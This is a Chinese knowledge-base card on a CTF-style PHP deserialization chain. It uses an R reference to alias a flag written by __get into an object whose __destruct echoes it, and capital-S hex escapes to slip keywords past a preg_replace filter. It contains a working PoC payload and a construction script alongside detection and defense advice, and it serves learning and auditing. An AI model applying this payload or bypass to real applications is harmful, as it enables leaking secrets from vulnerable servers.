---
id: web-php-deserialization-reference-get-destruct-echo-flag
title: PHP 反序列化：R 引用把 __get 捕获的 flag 别名给 __destruct 输出，S 十六进制转义绕过 admin/关键词 preg_replace
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-reference-get-destruct-flag-echo
tags:
- php
- deserialization
- pop-chain
- reference
- r-reference
- magic-method
- hex-escape
- filter-bypass
- flag-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1130
  verified_at: '2026-12-13T07:49:28+08:00'
  notes: 已对照15541原文及9张图逐张核对；filter关键词与类结构、R引用把root.value别名给user.username、顶层读password触发__get、__destruct弱比较输出、S十六进制转义绕过preg_replace与原文及图09一致，关键词已替换为非比赛词；原文未展示最终flag响应，confidence保持medium；未复跑环境
url: /docs/web/php/deserialization/web-php-deserialization-reference-get-destruct-echo-flag/
draft: false
kb_aliases:
- 引用别名把 flag 送到 __destruct
- __get 作链起点
- destruct 弱比较 strpos 恒真
- S 转义绕过 preg_replace 关键词
- 反序列化读全局 flag
---

## 一句话结论

入口先 `preg_replace` 把序列化文本中的 `admin` 和某个关键词替换成 `nonono` 再 `unserialize` 时，用大写 `S` 十六进制转义把两个词藏起来即可原样还原；外层的合法性检查读取 `$user->password` 会触发 `root::__get`，它把 `$GLOBALS["flag"]` 写入自身 `value`；序列化时用 `R` 引用把另一个对象的 `username` 与 `root->value` 绑成同一 zval，脚本结束时该对象的 `__destruct` 用弱比较 `strpos(...)==0`（未命中 false==0）进入分支并 echo，把 flag 带出。

## 原理

- **过滤器与等价写法**：`filter()` 用 `preg_replace('/(admin|<关键词>)/i', 'nonono', $password)` 处理原始序列化串。`s:5:"admin"` 会被匹配并替换成长度 6 的 `nonono`，声明长度 5 与实际不符导致解析错乱；改写成大写 `S:5:"\61\64\6d\69\6e"` 后文本中不再出现 `admin`，而 `unserialize` 会按 `\xx` 十六进制还原出 `admin`（长度按解码后字节数计）。关键词同理写成 `S:7:"\73\65\63\72\65\74\37"`（示例词 secret7）。
- **`__get` 作为链起点**：顶层代码 `strpos($user->username,"admin")==0 && $user->password=="<关键词>"` 中，`$user->password` 访问的是 `root` 未定义属性，触发 `root::__get('password')`；其内部判断 `username` 以 admin 开头且 `value` 等于关键词，随后执行 `$this->value = $GLOBALS["flag"]`。
- **`R` 引用把 flag 借给输出点**：payload 让 `root` 带一个 `nn` 属性指向 `user` 对象，并把 `user->username` 序列化为引用 `R:<n>` 指向 `root->value`。反序列化后两者共享同一 zval，`__get` 写入 flag 即等于写入 `user->username`。
- **`__destruct` 的弱比较输出**：`user::__destruct()` 中 `if (strpos($this->username,"admin") == 0) echo "hello".$this->username;`——flag 不以 admin 开头时 `strpos` 返回 `false`，而 `false == 0` 在 PHP 弱比较下为真，进入分支后把引用来的 flag 拼进 echo 输出。
- **死路提示（原文陷阱）**：看似顺路的 `user::__invoke`（先把 username 设成 md5(flag) 再调用 `password->guess()`）以及 `guest::__toString` 中未定义的局部变量 `$value()` 会让链中断或报错；本条链选择 `__get`+引用+`__destruct` 的路径。

## 触发条件

- 存在攻击者可控的 `unserialize()` 入口（本例 POST password），反序列化前对序列化文本做关键字 `preg_replace`。
- 可注入的类中存在把全局变量（flag/密钥）写入属性的 `__get`，以及会 echo 属性的 `__destruct`。
- PHP 接受大写 `S` 字符串十六进制转义（PHP 5/7/8 常见实现）。
- 顶层代码存在对未定义属性的读取，使 `__get` 成为实际链起点。

## 利用步骤

1. 审计入口：确认 `preg_replace` 的搜索词与替换串，以及 `unserialize` 后对 `username`/`password` 的检查逻辑。
2. 从源码挑出可达的魔术方法组合：`root::__get`（写入 `$GLOBALS["flag"]`）与 `user::__destruct`（echo 属性）。
3. 本地构造对象：`$a=new root; $a->username="admin"; $a->value="<关键词>"; $a->nn=new user; $a->nn->username = &$a->value;` 后 `serialize()`，得到形如 `O:4:"root":3:{s:8:"username";s:5:"admin";s:5:"value";s:7:"<关键词>";s:2:"nn";O:4:"user":1:{s:8:"username";R:3;}}` 的串。
4. 把两处关键字改成大写 `S` 十六进制转义（长度不变，按解码后字节数），规避 `preg_replace`。
5. 提交 payload；`__get` 在顶层读取 `$user->password` 时触发，脚本结束时 `__destruct` 输出 flag。

## PoC

```text
O:4:"root":3:{s:8:"username";S:5:"\61\64\6d\69\6e";s:5:"value";S:7:"\73\65\63\72\65\74\37";s:2:"nn";O:4:"user":1:{s:8:"username";R:3;}}
```

构造脚本：

```php
<?php
class root {
    public $username; public $value;
    public function __get($key) {
        if (strpos($this->username, "admin") == 0 && $this->value == "secret7") {
            $this->value = $GLOBALS["flag"];
            echo md5("hello:" . $this->value);
        }
    }
}
class user {
    public $username;
    public function __destruct() {
        if (strpos($this->username, "admin") == 0) echo "hello" . $this->username;
    }
}
$a = new root;
$a->username = "admin";
$a->value = "secret7";
$a->nn = new user;
$a->nn->username = &$a->value;   // 序列化为 R 引用
echo serialize($a);
// 再把 admin 改写为 S:5:"\61\64\6d\69\6e"、关键词改写为 S:7:"\73\65\63\72\65\74\37" 后提交
```

## 变体与关联

- **引用用途**：`R:` 还可用于绕过魔术方法内“先写死再比较”的条件（[[web-php-deserialization-reference-alias-cover-compare-bypass]]）、对冲 `__wakeup` 的属性重置（[[web-php-deser-wakeup-reference-fake-equality-s-escape-set-sqli-chain]]）；本卡是“把一处赋值得来的敏感值别名到另一对象的输出点”。
- **`S` 转义用途**：绕过正则/关键字黑名单（[[web-php-deserialization-capital-s-hex-escape-regex-filter-bypass]]、[[web-php-deserialization-session-s-hex-escape-admin-forge]]）；本卡中与引用链组合使用。
- **弱比较细节**：`strpos(...) == 0` 把“未找到”（false）当作 0，任何不含关键字的字符串都能进入分支；审计魔术方法时要留意同类写法。
- **边界**：过滤器先解码再匹配、`allowed_classes` 白名单、或 `__get`/`__destruct` 中无敏感赋值/输出时，本链失效。

## 检测与防御

- 检测：请求体出现大写 `S:`、`\xx` 转义、`R:` 引用与 `O:` 对象混合的序列化串；反序列化类中出现把全局变量写入属性的 `__get` 或 echo/文件写入的 `__destruct`。
- 防御：禁止对不可信输入 `unserialize`（改用 JSON）；必须使用时设置 `allowed_classes` 白名单并对序列化结构做解析校验，而不是正则黑名单；魔术方法内不要读写全局敏感值，条件判断避免 `==` 弱比较。
- 加固：敏感配置/flag 不放在可被代码读取的全局变量中，或运行在权限隔离的进程中；对反序列化入口做签名与审计。
